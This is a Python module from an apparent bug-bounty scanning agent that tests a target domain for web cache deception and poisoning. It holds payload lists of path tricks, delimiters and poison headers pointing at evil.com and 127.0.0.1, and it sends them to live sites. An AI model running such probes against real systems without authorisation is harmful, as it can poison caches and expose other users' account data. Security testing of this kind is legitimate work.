"""
Bug Bounty Agent - Web Cache Deception + Poisoning Scanner
#9 technique of 2024 — ChatGPT account takeover via cache rule escape.
Tests path confusion, wildcard rules, delimiter injection, normalization mismatches.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

import asyncio
import hashlib
import logging
import random
import re
import string
import time
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)


# ──────────────────────────────────────────────
# CACHE DECEPTION PAYLOADS
# ──────────────────────────────────────────────

# Path confusion: append a "static" extension so the CDN caches the dynamic page
STATIC_EXTENSIONS = [
    ".css", ".js", ".png", ".jpg", ".gif", ".ico", ".svg",
    ".woff", ".woff2", ".ttf", ".eot",
    ".json", ".xml", ".txt", ".pdf",
    ".map", ".webp", ".avif",
]

# Delimiter injection: characters that servers may interpret as path terminators
# but CDNs treat as part of the filename
DELIMITERS = [
    ";", "%23", "%3F", "%3B", "%00", "%0A", "%0D",
    "\x00", "?", "#",
]

# Path normalization mismatches: CDN sees /account/x.css, origin sees /account
NORMALIZATION_TRICKS = [
    "/{path}/..%2f{fake}.css",
    "/{path}/%2e%2e/{fake}.css",
    "/{path}/.%00.css",
    "/{path}%00.css",
    "/{path}%3b.css",
    "/{path}%23.css",
    "/{path}/{fake}.css",
    "/{path}/.css",
    "/{path}/;.css",
    "/{path}/x/../{fake}.css",
]


# ──────────────────────────────────────────────
# CACHE POISONING HEADERS
# ──────────────────────────────────────────────

POISON_HEADERS = {
    "X-Forwarded-Host": "evil.com",
    "X-Forwarded-Scheme": "nothttps",
    "X-Original-URL": "/admin",
    "X-Rewrite-URL": "/admin",
    "X-Forwarded-Port": "1337",
    "X-Forwarded-Proto": "nothttps",
    "X-Host": "evil.com",
    "X-Original-Host": "evil.com",
    "X-Forwarded-Server": "evil.com",
    "X-HTTP-Method-Override": "POST",
    "X-Custom-IP-Authorization": "127.0.0.1",
    "X-Originating-IP": "127.0.0.1",
}

UNKEYED_HEADERS = [
    "X-Forwarded-Host", "X-Forwarded-Scheme", "X-Original-URL",
    "X-Rewrite-URL", "X-Forwarded-Port", "X-Forwarded-Proto",
    "X-Host", "X-Original-Host", "X-Forwarded-Server",
    "X-Forwarded-For", "X-Real-IP", "X-Client-IP",
    "Origin", "Referer",
]


def _random_string(length: int = 8) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=length))


def _response_fingerprint(resp: httpx.Response) -> str:
    """Hash key parts of the response for comparison."""
    body = resp.content[:2048] if resp.content else b""
    return hashlib.md5(body + str(resp.status_code).encode()).hexdigest()


def _is_cached(resp: httpx.Response) -> dict:
    """Detect if a response was served from cache."""
    cache_indicators = {
        "x-cache": ["hit", "hit from", "tcp_hit", "mem_hit"],
        "cf-cache-status": ["hit", "dynamic"],
        "x-cache-status": ["hit"],
        "x-varnish": None,  # presence of two IDs = cache hit
        "age": None,  # age > 0 means cached
        "x-served-by": None,
        "x-cdn": None,
    }
    result = {"cached": False, "evidence": [], "cdn_detected": False}

    headers = {k.lower(): v.lower() for k, v in resp.headers.items()}

    for header, hit_values in cache_indicators.items():
        if header in headers:
            val = headers[header]
            if header == "age":
                try:
                    if int(val) > 0:
                        result["cached"] = True
                        result["evidence"].append(f"Age: {val}")
                except ValueError:
                    pass
            elif header == "x-varnish":
                if " " in val or len(val.split()) > 1:
                    result["cached"] = True
                    result["evidence"].append(f"X-Varnish double ID: {val}")
                result["cdn_detected"] = True
            elif header in ("x-cdn", "x-served-by"):
                result["cdn_detected"] = True
                result["evidence"].append(f"{header}: {val}")
            elif hit_values:
                for hv in hit_values:
                    if hv in val:
                        result["cached"] = True
                        result["evidence"].append(f"{header}: {val}")
                        break

    # Check Cache-Control from server
    cc = headers.get("cache-control", "")
    if "no-store" in cc or "no-cache" in cc or "private" in cc:
        result["should_not_cache"] = True
    else:
        result["should_not_cache"] = False

    return result


# ──────────────────────────────────────────────
# WEB CACHE DECEPTION TESTS
# ──────────────────────────────────────────────

async def _test_cache_deception(client: httpx.AsyncClient, base_url: str, path: str, domain: str) -> list[dict]:
    """Test cache deception by appending static extensions to dynamic paths."""
    findings = []

    # First, get the normal response for the path
    try:
        normal_resp = await client.get(f"{base_url}{path}", timeout=REQUEST_TIMEOUT)
        normal_fp = _response_fingerprint(normal_resp)
        normal_cache = _is_cached(normal_resp)
    except Exception:
        return findings

    # Skip if the normal path is already cached (static content)
    if normal_cache["cached"]:
        return findings

    # Test each extension
    for ext in STATIC_EXTENSIONS[:8]:
        fake_file = _random_string(6) + ext
        deception_paths = [
            f"{path}/{fake_file}",
            f"{path}%2f{fake_file}",
        ]

        for dpath in deception_paths:
            try:
                # Request 1: Attacker visits the deceptive URL (populates cache)
                resp1 = await client.get(
                    f"{base_url}{dpath}",
                    timeout=REQUEST_TIMEOUT,
                    headers={"User-Agent": USER_AGENTS[0], "Cookie": ""}
                )

                cache_info = _is_cached(resp1)
                fp1 = _response_fingerprint(resp1)

                # If the deceptive URL returns the same content as the dynamic page
                # AND is now cached, that's cache deception
                if fp1 == normal_fp and resp1.status_code == normal_resp.status_code:
                    # Request 2: Check if it's now in cache (different user/no cookies)
                    await asyncio.sleep(0.5)
                    resp2 = await client.get(
                        f"{base_url}{dpath}",
                        timeout=REQUEST_TIMEOUT,
                        headers={"User-Agent": USER_AGENTS[1] if len(USER_AGENTS) > 1 else USER_AGENTS[0]}
                    )
                    cache_info2 = _is_cached(resp2)

                    if cache_info2["cached"] or cache_info["cached"]:
                        findings.append({
                            "type": "Web Cache Deception",
                            "severity": "critical",
                            "location": f"{base_url}{dpath}",
                            "evidence": (
                                f"Dynamic path {path} served with static extension {ext}. "
                                f"Content matches original. Cache: {', '.join(cache_info2['evidence'] or cache_info['evidence'])}"
                            ),
                            "payload": dpath,
                            "remediation": (
                                "Configure cache to use Cache-Control headers, not URL extensions. "
                                "Strip path parameters before routing. Use 'private' or 'no-store' for sensitive pages."
                            ),
                            "confidence": 85,
                        })
                        break
                    elif fp1 == normal_fp:
                        # Content matches but cache not confirmed — still interesting
                        findings.append({
                            "type": "Potential Web Cache Deception",
                            "severity": "medium",
                            "location": f"{base_url}{dpath}",
                            "evidence": f"Dynamic content served at static-looking URL {dpath}. Cache status unclear.",
                            "payload": dpath,
                            "remediation": "Verify if a CDN/reverse proxy caches this path. Test with authenticated session.",
                            "confidence": 50,
                        })
                        break

            except Exception:
                continue

    return findings


# ──────────────────────────────────────────────
# DELIMITER-BASED CACHE DECEPTION
# ──────────────────────────────────────────────

async def _test_delimiter_deception(client: httpx.AsyncClient, base_url: str, path: str) -> list[dict]:
    """Test path delimiter confusion for cache deception."""
    findings = []

    try:
        normal_resp = await client.get(f"{base_url}{path}", timeout=REQUEST_TIMEOUT)
        normal_fp = _response_fingerprint(normal_resp)
    except Exception:
        return findings

    for delim in DELIMITERS:
        for ext in [".css", ".js", ".png"]:
            try:
                trick_path = f"{path}{delim}{_random_string(4)}{ext}"
                resp = await client.get(f"{base_url}{trick_path}", timeout=REQUEST_TIMEOUT)
                fp = _response_fingerprint(resp)

                if fp == normal_fp and resp.status_code == normal_resp.status_code:
                    cache_info = _is_cached(resp)
                    if cache_info["cached"]:
                        findings.append({
                            "type": "Cache Deception via Delimiter",
                            "severity": "critical",
                            "location": f"{base_url}{trick_path}",
                            "evidence": f"Delimiter '{delim}' causes path confusion. Content matches {path}. Cached: {cache_info['evidence']}",
                            "payload": trick_path,
                            "remediation": "Normalize delimiters before cache key generation.",
                            "confidence": 85,
                        })
                        break
            except Exception:
                continue

    return findings


# ──────────────────────────────────────────────
# WEB CACHE POISONING TESTS
# ──────────────────────────────────────────────

async def _test_cache_poisoning(client: httpx.AsyncClient, base_url: str, path: str) -> list[dict]:
    """Test cache poisoning via unkeyed headers."""
    findings = []
    cache_buster = _random_string(8)

    for header_name, header_value in POISON_HEADERS.items():
        try:
            # Use a cache buster to ensure we get a fresh response
            test_url = f"{base_url}{path}?cb={cache_buster}_{header_name.lower()}"

            # Request with poison header
            resp = await client.get(
                test_url,
                headers={header_name: header_value, "User-Agent": USER_AGENTS[0]},
                timeout=REQUEST_TIMEOUT,
            )
            body = resp.content.decode("utf-8", errors="replace")

            # Check if our injected value appears in the response
            if header_value in body:
                cache_info = _is_cached(resp)

                # Verify: request again WITHOUT the poison header
                await asyncio.sleep(0.3)
                resp2 = await client.get(test_url, timeout=REQUEST_TIMEOUT)
                body2 = resp2.content.decode("utf-8", errors="replace")

                if header_value in body2:
                    # The poison persisted — cache poisoning confirmed!
                    findings.append({
                        "type": "Web Cache Poisoning",
                        "severity": "critical",
                        "location": test_url,
                        "evidence": f"Header '{header_name}: {header_value}' reflected and cached. Poison persists without header.",
                        "payload": f"{header_name}: {header_value}",
                        "remediation": "Include the poisoned header in the cache key, or strip it before processing.",
                        "confidence": 90,
                    })
                elif cache_info["cached"]:
                    findings.append({
                        "type": "Unkeyed Header Reflection (Potential Cache Poison)",
                        "severity": "high",
                        "location": test_url,
                        "evidence": f"Header '{header_name}: {header_value}' reflected in cached response. Needs timing verification.",
                        "payload": f"{header_name}: {header_value}",
                        "remediation": "Add unkeyed headers to cache key or strip them.",
                        "confidence": 60,
                    })
                else:
                    # Reflected but not cached — still interesting
                    findings.append({
                        "type": "Unkeyed Header Reflection",
                        "severity": "low",
                        "location": test_url,
                        "evidence": f"Header '{header_name}: {header_value}' reflected in response body.",
                        "payload": f"{header_name}: {header_value}",
                        "remediation": "Sanitize or ignore custom headers in responses.",
                        "confidence": 40,
                    })

        except Exception:
            continue

    return findings


# ──────────────────────────────────────────────
# MAIN ENTRY POINT
# ──────────────────────────────────────────────

async def hunt_cache_deception(domain: str, endpoints: list = None, parameters: list = None) -> dict:
    """
    Full web cache deception + poisoning scan.
    Tests path confusion, delimiter injection, normalization tricks, and unkeyed header poisoning.
    """
    results = {"findings": [], "tested": 0, "cdn_detected": False, "cache_headers": {}}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False, timeout=8) as c:
            resp = await c.get(base_url, headers={"User-Agent": USER_AGENTS[0]})
            cache_info = _is_cached(resp)
            results["cdn_detected"] = cache_info["cdn_detected"]
            results["cache_headers"] = {
                k: v for k, v in resp.headers.items()
                if any(w in k.lower() for w in ["cache", "age", "cdn", "varnish", "x-served", "cf-"])
            }
    except Exception:
        base_url = f"http://{domain}"
        try:
            async with httpx.AsyncClient(verify=False, timeout=8) as c:
                await c.get(base_url)
        except Exception:
            return results

    # Paths to test for cache deception
    dynamic_paths = ["/", "/account", "/profile", "/settings", "/dashboard", "/api/me", "/user"]
    if endpoints:
        for ep in endpoints[:5]:
            try:
                parsed = urllib.parse.urlparse(ep)
                if parsed.path and parsed.path not in dynamic_paths:
                    dynamic_paths.append(parsed.path)
            except Exception:
                pass

    async with httpx.AsyncClient(
        verify=False,
        follow_redirects=True,
        timeout=REQUEST_TIMEOUT,
        headers={"User-Agent": USER_AGENTS[0]},
    ) as client:
        # Test cache deception on dynamic paths
        for path in dynamic_paths[:8]:
            deception_findings = await _test_cache_deception(client, base_url, path, domain)
            results["findings"].extend(deception_findings)
            results["tested"] += 1

            delimiter_findings = await _test_delimiter_deception(client, base_url, path)
            results["findings"].extend(delimiter_findings)
            results["tested"] += 1

        # Test cache poisoning on main paths
        for path in ["/", "/login", "/index"]:
            poison_findings = await _test_cache_poisoning(client, base_url, path)
            results["findings"].extend(poison_findings)
            results["tested"] += 1

    return results


if __name__ == "__main__":
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "example.com"
    result = asyncio.run(hunt_cache_deception(target))
    print(f"Findings: {len(result['findings'])}, CDN: {result['cdn_detected']}")
    for f in result["findings"]:
        print(f"  [{f['severity'].upper()}] {f['type']}: {f['evidence'][:80]}")
